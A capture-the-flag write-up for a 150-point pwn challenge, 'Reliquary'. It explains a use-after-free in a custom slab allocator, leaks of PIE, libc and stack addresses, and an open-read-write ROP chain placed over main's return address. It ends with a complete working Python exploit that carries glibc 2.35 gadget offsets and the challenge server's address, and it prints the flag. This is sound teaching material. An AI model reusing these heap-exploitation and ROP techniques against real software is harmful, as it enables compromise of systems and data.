# Reliquary

**Category:** Pwn · **Points:** 150 · **Author:** devjr
**Files:** `reliquary` (PIE, stripped), `libc.so.6` (glibc 2.35), `ld-linux-x86-64.so.2`
**Remote:** `nc 20.207.193.56 9101`
**Flag:** `BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}`

## Intro

Reliquary is a heap note-taker with five options: forge, inspect, reforge, discard, leave. It allocates from its own tiny slab allocator living in the binary's BSS, not from glibc's heap, and it loads a seccomp filter. Protections are Full RELRO, NX, stack canary, and PIE. The allowed syscalls include open, read, and write but not execve, which is the signature of an open-read-write challenge: we have to open the flag file and print it ourselves.

Having the exact libc and loader is a gift. We run the binary locally with the server's libc so every offset matches:

> `./ld-linux-x86-64.so.2 --library-path . ./reliquary`

## The bug

`discard` frees both the relic struct and its data buffer onto the slab's free list, but it never sets `table[i] = NULL`. So after `discard(0)`, `table[0]` still points at the freed struct. That is a use-after-free: we can still inspect and reforge a freed relic.

## Leaking the PIE base

Each relic uses two slab chunks, one for its 48-byte struct and one for its data. The free list is LIFO, and freeing writes the previous head pointer into the freed chunk. So:

- `forge #0` takes chunks c0 (struct) and c1 (data).
- `discard #0` pushes c1 then c0, and writes c0's address into c1.
- `inspect #0` prints `table[0]->data`, which is c1, and c1 now holds a BSS pointer.

Subtracting the known slab offset from that pointer gives the binary base. PIE defeated.

## Arbitrary read and write

Right after the discard, the free list is c1 then c0. The next forge pops two chunks: the new struct lands on c1, and the new data buffer lands on c0. But `table[0]` still points at c0, so the bytes we type as that relic's data become c0's bytes, and c0 is relic 0's own struct. We now control relic 0's `size` and `data` pointer:

- Set `{size=N, data=ADDR}` and `inspect #0` to read N bytes at ADDR.
- Set `{size=N, data=ADDR}` and `reforge #0` to write N bytes to ADDR.

We rewrite c0 whenever we want through reforge of the second relic, whose data buffer is c0. Clean, reusable primitives.

## libc, then the stack

Arbitrary-read the GOT entry for `puts` to get a libc address, then subtract its offset for the libc base. Arbitrary-read libc's `environ` to get a live stack address.

## Overwriting main's return address

Full RELRO rules out GOT overwrites, so the target is main's saved return address on the stack. When you pick leave, main executes `ret`. We locate the slot by dumping stack near `environ` and searching for the known value `libc_base + 0x29d90` (the instruction after `__libc_start_call_main`'s `call rax`), rather than trusting a hardcoded offset. Then we write an ORW chain over it: `open("flag.txt")`, `read`, `write` to us, `exit_group`.

## The remote gotcha

Locally the chain worked. Remotely it hung. The service runs behind a wrapper that keeps file descriptors 3, 4, 5 busy, so `open("flag.txt")` returns fd 6, not 3, and a hardcoded `read(3, ...)` blocks on the socket forever. The fix makes the chain read whatever fd `open` returned: after `open`, `rax` holds the real fd, and a `mov [rdx], rax` gadget stores it straight into the stack slot that `read`'s `pop rdi` is about to load. One more reliability detail: the program does a single `read()` per input, so we send the ROP chain eight bytes at a time to survive TCP fragmentation.

## Traps

- `open()` does not return fd 3 on the remote. A socket wrapper holds the low fds, so let the chain capture `rax` and reuse it.
- Find the return-address slot by value, by searching for `libc_base + 0x29d90`, not by a fixed offset, so it survives a different environment.
- One `read()` per input means a big blob can arrive fragmented. Write eight bytes at a time.

## TL;DR

`discard` frees a relic but leaves `table[i]` pointing at it (UAF). A freed chunk's leftover free-list pointer leaks the PIE base. Re-allocating overlaps a freed data buffer onto a freed struct that the table still references, which gives arbitrary read and write. Read the GOT for libc, read `environ` for the stack, overwrite main's return address with a self-patching ORW ROP chain (open, read, write, with the fd captured from `rax`), and pick leave to fire it.

## Reproduce

1. Dependencies: a Linux shell and the Python 3 standard library only. No pwntools. We used WSL Ubuntu.
2. Run against the server: `python3 exploit.py remote`. It connects to `20.207.193.56:9101`, runs the whole chain, and prints the flag.
3. Local sanity check: `mkdir -p /tmp/t && echo 'flag{local}' > /tmp/t/flag.txt && python3 exploit.py /tmp/t`. Set the loader folder `d` in the `IO` class to the directory holding `reliquary`, `libc.so.6`, and `ld-linux-x86-64.so.2`.

## Full exploit

```python
#!/usr/bin/env python3
# Reliquary: custom-slab UAF -> arbitrary R/W -> leak PIE/libc/stack
# -> overwrite main() return addr with a self-patching ORW ROP chain.
import sys, socket, struct, time, subprocess

HOST, PORT = "20.207.193.56", 9101

# ---- libc 2.35 offsets (from the provided libc.so.6) ----
OFF_PUTS, OFF_ENVIRON, OFF_RETMAIN = 0x80d70, 0x222200, 0x29d90
G_POP_RDI, G_POP_RSI = 0x2a3e5, 0x2be51
G_POP_RDX_RBX, G_POP_RAX, G_SYSCALL, G_MOV_RDX_RAX = 0x90399, 0x45e40, 0x91206, 0x3a410
# ---- binary (PIE) relative ----
GOT_PUTS, POOL0, BUF_BSS = 0x3f88, 0x40e0, 0x6000

p64 = lambda x: struct.pack("<Q", x & (2**64-1))
u64 = lambda b: struct.unpack("<Q", b.ljust(8, b"\0"))[0]

class IO:
    def __init__(self, mode):
        self.buf = b""
        if mode == "remote":
            self.s = socket.create_connection((HOST, PORT), timeout=10); self.s.settimeout(2)
            self.send = self.s.sendall
            def _r(n):
                try: return self.s.recv(n)
                except socket.timeout: return b""
            self._recv = _r
        else:  # local: run under the provided loader+libc, cwd = `mode`
            d = "."  # <-- set to the folder holding reliquary/libc/ld, or use absolute path
            self.p = subprocess.Popen([f"{d}/ld-linux-x86-64.so.2","--library-path",d,f"{d}/reliquary"],
                cwd=mode, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
            self.send = lambda b: (self.p.stdin.write(b), self.p.stdin.flush())
            self._recv = lambda n: self.p.stdout.read1(n)
    def recvn(self, n):
        while len(self.buf) < n:
            c = self._recv(4096)
            if not c: break
            self.buf += c
        r, self.buf = self.buf[:n], self.buf[n:]; return r
    def until(self, tok, t=10):
        end = time.time()+t
        while tok not in self.buf:
            c = self._recv(4096)
            if c: self.buf += c
            elif time.time() > end: raise TimeoutError(repr(self.buf[-80:]))
        i = self.buf.index(tok)+len(tok); r, self.buf = self.buf[:i], self.buf[i:]; return r

# menu helpers
def forge(io, size, data):
    io.until(b"> "); io.send(b"1\n")
    io.until(b"): "); io.send(str(size).encode()+b"\n")
    io.until(b"bytes: "); io.send(data); io.until(b"forged relic")
def inspect(io, idx, size):
    io.until(b"> "); io.send(b"2\n")
    io.until(b"which: "); io.send(str(idx).encode()+b"\n")
    out = io.recvn(size); io.recvn(1); return out
def reforge(io, idx, data):
    io.until(b"> "); io.send(b"3\n")
    io.until(b"which: "); io.send(str(idx).encode()+b"\n")
    io.until(b"bytes: "); io.send(data); io.until(b"reforged")
def discard(io, idx):
    io.until(b"> "); io.send(b"4\n")
    io.until(b"which: "); io.send(str(idx).encode()+b"\n"); io.until(b"discarded")
def leave(io):
    io.until(b"> "); io.send(b"5\n")

def pwn(mode, filename=b"flag.txt"):
    io = IO(mode); io.until(b"forgot.")

    # (1-3) PIE leak via UAF: free leaves table[0] dangling; freed data buf holds a BSS ptr
    forge(io, 0x30, b"A"*0x30)                 # struct=c0, data=c1
    discard(io, 0)                             # free-list: c1 -> c0 ; writes c1[0:8]=c0
    binbase = u64(inspect(io, 0, 0x30)[:8]) - POOL0
    assert binbase & 0xfff == 0, "PIE leak failed"

    # (4) overlap: forge reuses c1 as struct and c0 as data buffer; table[0] still = c0.
    #     Set fake relic #0 {size=8, data=GOT_puts} and inspect -> libc leak.
    forge(io, 0x30, (p64(0)+p64(8)+p64(binbase+GOT_PUTS)).ljust(0x30, b"\0"))
    libc = u64(inspect(io, 0, 8)) - OFF_PUTS
    assert libc & 0xfff == 0, "libc leak failed"

    def set_fake(size, ptr): reforge(io, 1, (p64(0)+p64(size)+p64(ptr)).ljust(0x30, b"\0"))
    def aread(addr, n): set_fake(n, addr); return inspect(io, 0, n)
    def awrite8(addr, data):                   # write 8 bytes at a time (reliable over TCP)
        for i in range(0, len(data), 8):
            set_fake(len(data[i:i+8]), addr+i); reforge(io, 0, data[i:i+8])

    # (5) stack leak + locate main()'s return slot by searching for libc+0x29d90
    env = u64(aread(libc+OFF_ENVIRON, 8))
    win = env - 0x400
    dump = aread(win, 0x420)
    idx = dump.find(p64(libc+OFF_RETMAIN))
    assert idx != -1, "main ret addr not found"
    ret_slot = win + idx

    # (6) self-patching ORW chain: open() fd (rax) -> store into read()'s pop-rdi slot
    buf = binbase + BUF_BSS; N = 0x200
    g = []
    g += [libc+G_POP_RDI, 0]            # [1] filename addr (patched below)
    g += [libc+G_POP_RSI, 0]
    g += [libc+G_POP_RDX_RBX, 0, 0]
    g += [libc+G_POP_RAX, 2, libc+G_SYSCALL]           # open(fname,0,0) -> rax=fd
    g += [libc+G_POP_RDX_RBX, 0, 0]     # [11] rdx = &read_fd_slot (patched below)
    g += [libc+G_MOV_RDX_RAX]           # *read_fd_slot = fd
    g += [libc+G_POP_RDI, 0]            # [15] fd placeholder (overwritten at runtime)
    rd = len(g)-1
    g += [libc+G_POP_RSI, buf]
    g += [libc+G_POP_RDX_RBX, N, 0]
    g += [libc+G_POP_RAX, 0, libc+G_SYSCALL]           # read(fd, buf, N)
    g += [libc+G_POP_RDI, 1]
    g += [libc+G_POP_RSI, buf]
    g += [libc+G_POP_RDX_RBX, N, 0]
    g += [libc+G_POP_RAX, 1, libc+G_SYSCALL]           # write(1, buf, N)
    g += [libc+G_POP_RAX, 231, libc+G_POP_RDI, 0, libc+G_SYSCALL]  # exit_group(0)
    g[1]  = ret_slot + len(g)*8         # filename lives right after the chain
    g[11] = ret_slot + rd*8             # address of the read-fd slot
    blob = b"".join(p64(x) for x in g) + filename + b"\0"
    if len(blob) % 8: blob += b"\0"*(8-len(blob)%8)
    awrite8(ret_slot, blob)

    # (7) trigger: main returns into our chain
    leave(io)
    out = io.buf; io.buf = b""; end = time.time()+6
    while time.time() < end:
        c = io._recv(4096)
        if c: out += c
        else: time.sleep(0.05)
        if b"}" in out: break
    return out

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "remote"
    data = pwn(mode)
    import re
    m = re.search(rb"[A-Za-z0-9_]+\{[^}]*\}", data)
    print("[+] FLAG:", m.group().decode() if m else "(not found)")
    sys.stdout.buffer.write(b"[raw] " + data.strip(b"\x00") + b"\n")
```
